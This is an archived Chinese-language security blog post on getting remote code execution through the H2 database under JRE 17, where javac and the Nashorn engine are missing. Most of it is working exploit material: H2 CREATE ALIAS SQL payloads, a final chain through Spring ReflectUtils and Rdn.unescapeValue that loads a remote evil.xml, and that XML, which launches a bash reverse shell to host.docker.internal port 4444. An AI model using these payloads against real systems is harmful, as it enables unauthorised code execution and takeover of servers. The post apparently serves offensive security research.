---
title: H2 RCE 在 JRE 17 环境下的利用
author: X1r0z
blog_name: X1r0z Blog
blog_url: https://exp10it.io/
source_url: https://exp10it.io/posts/h2-rce-in-jre-17
published_at: '2025-03-24'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Java
- JRE
- H2
summary: H2 RCE 在 JRE 17 环境下的利用
license: 版权归原作者所有
content_hash: sha256:43951430cbed46ab7f68893cde67543e1a79ab01005d96aea4f501a762392c31
---

> **原文标题**：H2 RCE 在 JRE 17 环境下的利用
> **作者 / 博客**：X1r0z（[X1r0z Blog](https://exp10it.io/)）
> **原文链接**：<https://exp10it.io/posts/h2-rce-in-jre-17>
> **发布日期**：2025-03-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这篇文章来源于去年研究的一个 RCE: <https://exp10it.io/2024/03/solarwinds-security-event-manager-amf-deserialization-rce-cve-2024-0692/> (~~算是炒冷饭了~~)

H2 数据库 RCE 的常规思路是用 CREATE ALIAS 定义 Java 方法, 这个过程会涉及到调用 javac 命令进行编译操作

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);return "test";}';
CALL EXEC ('open -a Calculator.app');
```

而众所周知 JRE 跟 JDK 的其中一个不同点在于前者没有 javac 命令, 因此在 JRE 环境下, 执行上述的 payload 会因为没有 javac 命令而报错

```
java.io.IOException: Cannot run program ""javac"": error=2, No such file or directory"; SQL statement:
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);return "test";}' [90028-232] (through reference chain: challenge.MyDataSource["connection"])] with root cause

java.io.IOException: error=2, No such file or directory
	at java.base/java.lang.ProcessImpl.forkAndExec(Native Method) ~[na:na]
	at java.base/java.lang.ProcessImpl.<init>(Unknown Source) ~[na:na]
	at java.base/java.lang.ProcessImpl.start(Unknown Source) ~[na:na]
	at java.base/java.lang.ProcessBuilder.start(Unknown Source) ~[na:na]
	at java.base/java.lang.ProcessBuilder.start(Unknown Source) ~[na:na]
	at org.h2.util.SourceCompiler.exec(SourceCompiler.java:387) ~[h2-2.3.232.jar!/:na]
	at org.h2.util.SourceCompiler.javacProcess(SourceCompiler.java:369) ~[h2-2.3.232.jar!/:na]
	at org.h2.util.SourceCompiler.javacCompile(SourceCompiler.java:286) ~[h2-2.3.232.jar!/:na]
	at org.h2.util.SourceCompiler$1.findClass(SourceCompiler.java:167) ~[h2-2.3.232.jar!/:na]
	at java.base/java.lang.ClassLoader.loadClass(Unknown Source) ~[na:na]
	at java.base/java.lang.ClassLoader.loadClass(Unknown Source) ~[na:na]
	at org.h2.util.SourceCompiler.getClass(SourceCompiler.java:179) ~[h2-2.3.232.jar!/:na]
	at org.h2.util.SourceCompiler.getMethod(SourceCompiler.java:244) ~[h2-2.3.232.jar!/:na]
	at org.h2.schema.FunctionAlias.loadFromSource(FunctionAlias.java:134) ~[h2-2.3.232.jar!/:na]
	at org.h2.schema.FunctionAlias.load(FunctionAlias.java:122) ~[h2-2.3.232.jar!/:na]
	at org.h2.schema.FunctionAlias.init(FunctionAlias.java:109) ~[h2-2.3.232.jar!/:na]
	at org.h2.schema.FunctionAlias.newInstanceFromSource(FunctionAlias.java:101) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.ddl.CreateFunctionAlias.update(CreateFunctionAlias.java:49) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.CommandContainer.update(CommandContainer.java:139) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.Command.executeUpdate(Command.java:304) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.Command.executeUpdate(Command.java:248) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.dml.RunScriptCommand.execute(RunScriptCommand.java:120) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.dml.RunScriptCommand.update(RunScriptCommand.java:71) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.CommandContainer.update(CommandContainer.java:139) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.Command.executeUpdate(Command.java:304) ~[h2-2.3.232.jar!/:na]
	at org.h2.command.Command.executeUpdate(Command.java:248) ~[h2-2.3.232.jar!/:na]
	at org.h2.engine.Engine.openSession(Engine.java:280) ~[h2-2.3.232.jar!/:na]
	at org.h2.engine.Engine.createSession(Engine.java:201) ~[h2-2.3.232.jar!/:na]
	at org.h2.engine.SessionRemote.connectEmbeddedOrServer(SessionRemote.java:344) ~[h2-2.3.232.jar!/:na]
	at org.h2.jdbc.JdbcConnection.<init>(JdbcConnection.java:124) ~[h2-2.3.232.jar!/:na]
	at org.h2.Driver.connect(Driver.java:59) ~[h2-2.3.232.jar!/:na]
	at java.sql/java.sql.DriverManager.getConnection(Unknown Source) ~[java.sql:na]
	at java.sql/java.sql.DriverManager.getConnection(Unknown Source) ~[java.sql:na]
```

此外, 在 Java 17 版本中删除了 Nashorn JavaScript 引擎 (更准确来说是在 Java 15 及以后被删除的), 因此下面这段 payload 也无法使用

```sql
String javascript = "//javascript\\njava.lang.Runtime.getRuntime().exec(\\"open -a Calculator\\")";
String url = "jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER test BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS '"+ javascript +"'";
```

那么有什么解决办法呢? 翻阅 H2 数据库的文档可知, CREATE ALIAS 除了创建 Java 函数外, 还能够直接引用已知的 Java 静态方法, 这个过程不需要 javac 命令

<https://h2database.com/html/features.html>

<https://h2database.com/html/datatypes.html>

<https://h2database.com/html/grammar.html>

![image-20240304153655560](./images/01.webp)

那么就可以尝试结合 Java 内置库或第三方依赖使用一些特定的静态方法完成 RCE

这个思路其实在去年的文章中已经初见端倪, 当时使用的是 commons-io + commons-beanutils 来实现任意文件写入 + 反射调用

这次再给出一个 Spring 环境下的利用: 利用 Spring 的 ReflectUtils 反射调用 ClassPathXmlApplicationContext 的构造方法

先照着官方文档写一段 payload

```sql
CREATE ALIAS CLASS_FOR_NAME FOR 'java.lang.Class.forName(java.lang.String)';
CREATE ALIAS NEW_INSTANCE FOR 'org.springframework.cglib.core.ReflectUtils.newInstance(java.lang.Class, java.lang.Class[], java.lang.Object[])';

SET @url_str='http://host.docker.internal:8000/evil.xml';
SET @context_clazz=CLASS_FOR_NAME('org.springframework.context.support.ClassPathXmlApplicationContext');
SET @string_clazz=CLASS_FOR_NAME('java.lang.String');

CALL NEW_INSTANCE(@context_clazz, ARRAY[@string_clazz], ARRAY[@url_str]);
```

但这里会存在一个问题, 如果直接这样执行 SQL 语句的话会报错

```
Caused by: org.h2.jdbc.JdbcSQLDataException: Data conversion error converting "CHARACTER VARYING to JAVA_OBJECT"; SQL statement:

CALL NEW_INSTANCE(@context_clazz, ARRAY[@string_clazz], ARRAY[@url_str]) [22018-232]
```

这是由于 H2 不支持 `JAVA_OBJECT` 与 VARCHAR (CHARACTER VARYING) 类型之间的转换

<https://github.com/h2database/h2database/issues/3389>

上面的 `@url_str` 属于 VARCHAR 类型, 而 ReflectUtils.newInstance 传入的参数 args 属于 Object 类型

![image-20250323113345506](./images/02.webp)

解决办法是找一个参数是 Object 类型并且返回值是 String 类型的静态方法, 间接实现类型的转换, 可以使用 CodeQL/Tabby 或者手工查找

```sql
import java

from Method m
where
  m.isPublic() and
  m.isStatic() and
  m.getNumberOfParameters() = 1 and
  m.getAParameter().getType() instanceof TypeString and
  m.getReturnType() instanceof TypeObject
select m
```

我选择的是 `javax.naming.ldap.Rdn.unescapeValue` 方法

```java
public static Object unescapeValue(String val) {

    char[] chars = val.toCharArray();
    int beg = 0;
    int end = chars.length;

    // Trim off leading and trailing whitespace.
    while ((beg < end) && isWhitespace(chars[beg])) {
        ++beg;
    }

    while ((beg < end) && isWhitespace(chars[end - 1])) {
        --end;
    }

    // Add back the trailing whitespace with a preceding '\'
    // (escaped or unescaped) that was taken off in the above
    // loop. Whether or not to retain this whitespace is decided below.
    if (end != chars.length &&
            (beg < end) &&
            chars[end - 1] == '\\') {
        end++;
    }
    if (beg >= end) {
        return "";
    }

    if (chars[beg] == '#') {
        // Value is binary (eg: "#CEB1DF80").
        return decodeHexPairs(chars, ++beg, end);
    }

    // Trim off quotes.
    if ((chars[beg] == '\"') && (chars[end - 1] == '\"')) {
        ++beg;
        --end;
    }

    StringBuilder builder = new StringBuilder(end - beg);
    int esc = -1; // index of the last escaped character

    for (int i = beg; i < end; i++) {
        if ((chars[i] == '\\') && (i + 1 < end)) {
            if (!Character.isLetterOrDigit(chars[i + 1])) {
                ++i;                            // skip backslash
                builder.append(chars[i]);       // snarf escaped char
                esc = i;
            } else {

                // Convert hex-encoded UTF-8 to 16-bit chars.
                byte[] utf8 = getUtf8Octets(chars, i, end);
                if (utf8.length > 0) {
                    try {
                        builder.append(new String(utf8, "UTF8"));
                    } catch (java.io.UnsupportedEncodingException e) {
                        // shouldn't happen
                    }
                    i += utf8.length * 3 - 1;
                } else { // no utf8 bytes available, invalid DN

                    // '/' has no meaning, throw exception
                    throw new IllegalArgumentException(
                        "Not a valid attribute string value:" +
                        val + ",improper usage of backslash");
                }
            }
        } else {
            builder.append(chars[i]);   // snarf unescaped char
        }
    }

    // Get rid of the unescaped trailing whitespace with the
    // preceding '\' character that was previously added back.
    int len = builder.length();
    if (isWhitespace(builder.charAt(len - 1)) && esc != (end - 1)) {
        builder.setLength(len - 1);
    }
    return builder.toString();
}
```

最终 payload

```sql
CREATE ALIAS CLASS_FOR_NAME FOR 'java.lang.Class.forName(java.lang.String)';
CREATE ALIAS NEW_INSTANCE FOR 'org.springframework.cglib.core.ReflectUtils.newInstance(java.lang.Class, java.lang.Class[], java.lang.Object[])';
CREATE ALIAS UNESCAPE_VALUE FOR 'javax.naming.ldap.Rdn.unescapeValue(java.lang.String)';

SET @url_str='http://host.docker.internal:8000/evil.xml';
SET @url_obj=UNESCAPE_VALUE(@url_str);
SET @context_clazz=CLASS_FOR_NAME('org.springframework.context.support.ClassPathXmlApplicationContext');
SET @string_clazz=CLASS_FOR_NAME('java.lang.String');

CALL NEW_INSTANCE(@context_clazz, ARRAY[@string_clazz], ARRAY[@url_obj]);
```

evil.xml

```xml
<?xml version="1.0" encoding="UTF-8" ?>
    <beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
        <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
            <constructor-arg>
            <list>
                <value>bash</value>
                <value>-c</value>
                <value><![CDATA[bash -i >& /dev/tcp/host.docker.internal/4444 0>&1]]></value>
            </list>
            </constructor-arg>
        </bean>
    </beans>
```

理论上结合不同的第三方依赖甚至 Java 内置库会有很多种利用思路, 本篇文章仅起到一个抛砖引玉的作用 (
